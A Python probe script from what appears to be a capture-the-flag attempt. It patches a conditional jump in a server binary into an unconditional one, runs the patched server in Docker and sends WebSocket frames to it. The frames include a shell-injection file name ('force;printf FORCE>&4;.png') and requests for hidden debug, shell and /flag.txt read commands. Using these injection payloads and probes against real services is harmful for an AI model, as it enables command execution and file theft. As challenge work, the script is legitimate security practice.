#!/usr/bin/env python3
from __future__ import annotations

import json
import os
from pathlib import Path
import shutil
import subprocess
import time


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "whws_forced_canary_branch_probe"
RUNTIME = OUT / "runtime"
SOCKDIR = OUT / "sock"
SOCK = SOCKDIR / "whws.sock"
SRC_RUNTIME = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
INNER = CHAL / "solve" / "attempt-codex-03" / "whws_inner" / "whws_inner.elf"
PATCHED = OUT / "whws_inner_force_canary.elf"
IMAGE = os.environ.get("WHCMS_IMAGE", "whcms-codex03-init:latest")
NAME = f"whcms-codex09-forcecanary-{os.getpid()}"


PATTERN_PREFIX = bytes.fromhex("25e0030000483d200200000f84")


def docker_env() -> dict[str, str]:
    env = os.environ.copy()
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    return env


def run(cmd: list[str], **kwargs) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        cmd,
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        env=docker_env(),
        **kwargs,
    )


def rel(path: Path) -> str:
    return str(path.relative_to(CHAL))


def chmod_tree(root: Path) -> None:
    for p in root.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def patch_inner() -> list[dict]:
    data = bytearray(INNER.read_bytes())
    patches = []
    start = 0
    while True:
        idx = data.find(PATTERN_PREFIX, start)
        if idx < 0:
            break
        if not (0x4150 <= idx < 0x5E10):
            start = idx + 1
            continue
        j = idx + len(PATTERN_PREFIX) - 2
        original = bytes(data[j : j + 6])
        if original[:2] != b"\x0f\x84":
            raise RuntimeError(f"bad pattern at {idx:#x}: {original.hex()}")
        # Replace near JE rel32 with JMP rel32; keep the same target and pad one byte.
        data[j] = 0xE9
        data[j + 1 : j + 5] = original[2:6]
        data[j + 5] = 0x90
        patches.append({"file_offset": idx, "branch_offset": j, "original": original.hex(), "patched": bytes(data[j : j + 6]).hex()})
        start = idx + 1
    PATCHED.write_bytes(data)
    os.chmod(PATCHED, 0o755)
    return patches


def reset_runtime() -> list[dict]:
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["config", "run", "uploads"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    SOCKDIR.mkdir(parents=True, exist_ok=True)
    for source_rel in ["config/uov_public.bin", "run/uov_private.json", "run/signer_secret"]:
        dst = RUNTIME / source_rel
        dst.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(SRC_RUNTIME / source_rel, dst)
    patches = patch_inner()
    chmod_tree(OUT)
    os.chmod(PATCHED, 0o755)
    return patches


def start_container() -> subprocess.Popen[bytes]:
    run(["docker", "rm", "-f", NAME], timeout=20)
    sh = f"""
set -euo pipefail
rm -f /work/{rel(SOCK)}
export PUBLIC_KEY_PATH=/app/config/uov_public.bin
export PRIVATE_KEY_PATH=/run/whcms/uov_private.json
export SIGNER_SECRET_PATH=/run/whcms/signer_secret
export UPLOAD_DIR=/app/uploads
export WS_SOCKET_PATH=/work/{rel(SOCK)}
gosu whcms /work/{rel(PATCHED)} > /work/{rel(OUT / 'inner.stdout')} 2> /work/{rel(OUT / 'inner.stderr')} &
sleep 300
""".strip()
    cmd = [
        "docker",
        "run",
        "--name",
        NAME,
        "--rm",
        "--platform",
        "linux/amd64",
        "-v",
        f"{CHAL}:/work",
        "-v",
        f"{RUNTIME / 'config'}:/app/config",
        "-v",
        f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{RUNTIME / 'run'}:/run/whcms",
        "--entrypoint",
        "/bin/bash",
        IMAGE,
        "-lc",
        sh,
    ]
    proc = subprocess.Popen(
        cmd,
        stdout=(OUT / "docker.stdout").open("wb"),
        stderr=(OUT / "docker.stderr").open("wb"),
        env=docker_env(),
    )
    deadline = time.time() + 25
    while time.time() < deadline:
        if proc.poll() is not None:
            raise RuntimeError(f"container exited rc={proc.returncode}")
        if SOCK.exists():
            return proc
        time.sleep(0.25)
    raise RuntimeError("patched socket not ready")


def ws_raw(label: str, frames: list[str]) -> dict:
    fp = OUT / f"frames_{label}.jsonl"
    fp.write_text("\n".join(frames) + "\n", encoding="utf-8")
    sh = (
        f"SOCK_PATH=/work/{rel(SOCK)} "
        f"FRAMES_JSONL=/work/{rel(fp)} "
        "perl /work/solve/attempt-codex-03/inner_ws_client.pl"
    )
    got = run(["docker", "exec", NAME, "/bin/bash", "-lc", sh], timeout=20)
    events = []
    for line in got.stdout.splitlines():
        try:
            events.append(json.loads(line))
        except json.JSONDecodeError:
            events.append({"kind": "raw", "value": line})
    return {"label": label, "returncode": got.returncode, "stderr": got.stderr, "events": events}


def j(obj: dict) -> str:
    return json.dumps(obj, separators=(",", ":"))


def recv_payloads(test: dict) -> list[str]:
    return [ev.get("value", "") for ev in test.get("events", []) if ev.get("kind") == "recv"]


def main() -> int:
    patches = reset_runtime()
    proc = None
    result: dict = {"patches": patches, "tests": []}
    try:
        proc = start_container()
        cases = {
            "control_empty": [],
            "unauth_message": [j({"type": "message", "text": "hello"})],
            "unauth_process": [j({"type": "process", "name": "force;printf FORCE>&4;.png"})],
            "empty_auth_then_process": [j({"type": "auth", "token": ""}), j({"type": "process", "name": "force;printf FORCE>&4;.png"})],
            "hidden_debug": [j({"type": "debug", "cmd": "id", "path": "/flag.txt"})],
            "hidden_flag": [j({"type": "flag", "path": "/flag.txt"})],
            "hidden_read": [j({"type": "read", "file": "/flag.txt"})],
            "hidden_shell": [j({"type": "shell", "cmd": "id"})],
        }
        for label, frames in cases.items():
            result["tests"].append(ws_raw(label, frames))
        result["inner_stdout_tail"] = (OUT / "inner.stdout").read_text(errors="replace")[-5000:] if (OUT / "inner.stdout").exists() else ""
        result["inner_stderr_tail"] = (OUT / "inner.stderr").read_text(errors="replace")[-5000:] if (OUT / "inner.stderr").exists() else ""
    finally:
        run(["docker", "rm", "-f", NAME], timeout=20)
        if proc and proc.poll() is None:
            proc.kill()

    summary = {
        "patch_count": len(patches),
        "patches": patches,
        "recv_by_label": {t["label"]: recv_payloads(t) for t in result["tests"]},
        "flag_like_labels": [
            t["label"]
            for t in result["tests"]
            if any("NHNC{" in p or "flag" in p.lower() or "FORCE" in p for p in recv_payloads(t))
        ],
        "errors": {t["label"]: t.get("stderr", "") for t in result["tests"] if t.get("returncode") != 0 or t.get("stderr")},
        "inner_stdout_tail": result.get("inner_stdout_tail", ""),
        "inner_stderr_tail": result.get("inner_stderr_tail", ""),
    }
    result["summary"] = summary
    (OUT / "report.json").write_text(json.dumps(result, indent=2) + "\n", encoding="utf-8")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n", encoding="utf-8")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
